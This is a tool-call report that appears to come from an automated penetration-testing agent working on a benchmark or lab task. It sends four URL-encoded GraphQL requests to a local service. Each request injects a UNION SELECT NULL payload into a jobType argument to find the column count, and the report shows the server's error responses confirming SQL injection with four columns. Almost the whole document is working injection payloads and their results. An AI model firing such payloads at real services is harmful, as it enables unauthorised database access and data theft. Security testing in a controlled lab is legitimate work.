# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Identifier**: union_sqli_column_and_metadata
- **Call ID**: 3ETjmvGmKQ8C8HpCqe2kENeIP19

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32841
concurrent: 4
delay-seconds: 0
https: auto
keyword: jobs
max-body-size: 8192
method: GET
paths: |-
    /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL--%20%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL--%20%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL%2CNULL--%20%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL%2CNULL%2CNULL--%20%22)%7Bname%7D%7D
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 4
[info] Concurrency: 4, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [4/4] /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL%2CNULL%2CNULL--%20%22)%7Bname%7D%7D -> Status: 200, Size: 165 bytes
[info] [2/4] /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL--%20%22)%7Bname%7D%7D -> Status: 200, Size: 186 bytes
[info] [1/4] /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL--%20%22)%7Bname%7D%7D -> Status: 200, Size: 186 bytes
[info] [3/4] /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL%2CNULL--%20%22)%7Bname%7D%7D -> Status: 200, Size: 186 bytes
[info] === Batch Request Summary ===
[info] Total: 4, Success: 4, Filtered: 0, Errors: 0
[info] Request #4: Found keyword 'jobs' in response
[info] Request #2: Found keyword 'jobs' in response
[info] Request #1: Found keyword 'jobs' in response
[info] Request #3: Found keyword 'jobs' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1782370568.txt
[info] === Batch HTTP Request Results ===
Total Requests: 4
Successful: 4
Filtered: 0
Errors: 0

--- Request #4 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL%2CNULL%2CNULL--%20%22)%7Bname%7D%7D
Status: 200
Size: 165 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:40:15 GMT
server: uvicorn
content-type: application/json
Content-Length: 165

{"data": null, "errors": [{"message": "Cannot return null for non-nullable field Job.name.", "locations": [{"line": 1, "column": 56}], "path": ["jobs", 0, "name"]}]}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 165
   6 | 
   7 > {"data": null, "errors": [{"message": "Cannot return null for non-nullable field Job.name.", "locations": [{"line": 1, "column": 56}], "path": ["jobs", 0, "name"]}]}
                                                                                                                                                         ^~~~~              


--- Request #2 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL--%20%22)%7Bname%7D%7D
Status: 200
Size: 186 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:40:15 GMT
server: uvicorn
content-type: application/json
Content-Length: 186

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 186
   6 | 
   7 > {"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}
                                                                                                                                                                                         ^~~~~   


--- Request #1 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL--%20%22)%7Bname%7D%7D
Status: 200
Size: 186 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:40:15 GMT
server: uvicorn
content-type: application/json
Content-Length: 186

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 186
   6 | 
   7 > {"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}
                                                                                                                                                                                         ^~~~~   


--- Request #3 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2CNULL%2CNULL--%20%22)%7Bname%7D%7D
Status: 200
Size: 186 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:40:15 GMT
server: uvicorn
content-type: application/json
Content-Length: 186

{"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 186
   6 | 
   7 > {"data": null, "errors": [{"message": "SELECTs to the left and right of UNION do not have the same number of result columns", "locations": [{"line": 1, "column": 2}], "path": ["jobs"]}]}
                                                                                                                                                                                         ^~~~~   



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /graphql?query=%7Bjobs(jobType%3A%22'%20UNION...   200      165       
[info] 2      /graphql?query=%7Bjobs(jobType%3A%22'%20UNION...   200      186       
[info] 1      /graphql?query=%7Bjobs(jobType%3A%22'%20UNION...   200      186       
[info] 3      /graphql?query=%7Bjobs(jobType%3A%22'%20UNION...   200      186       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
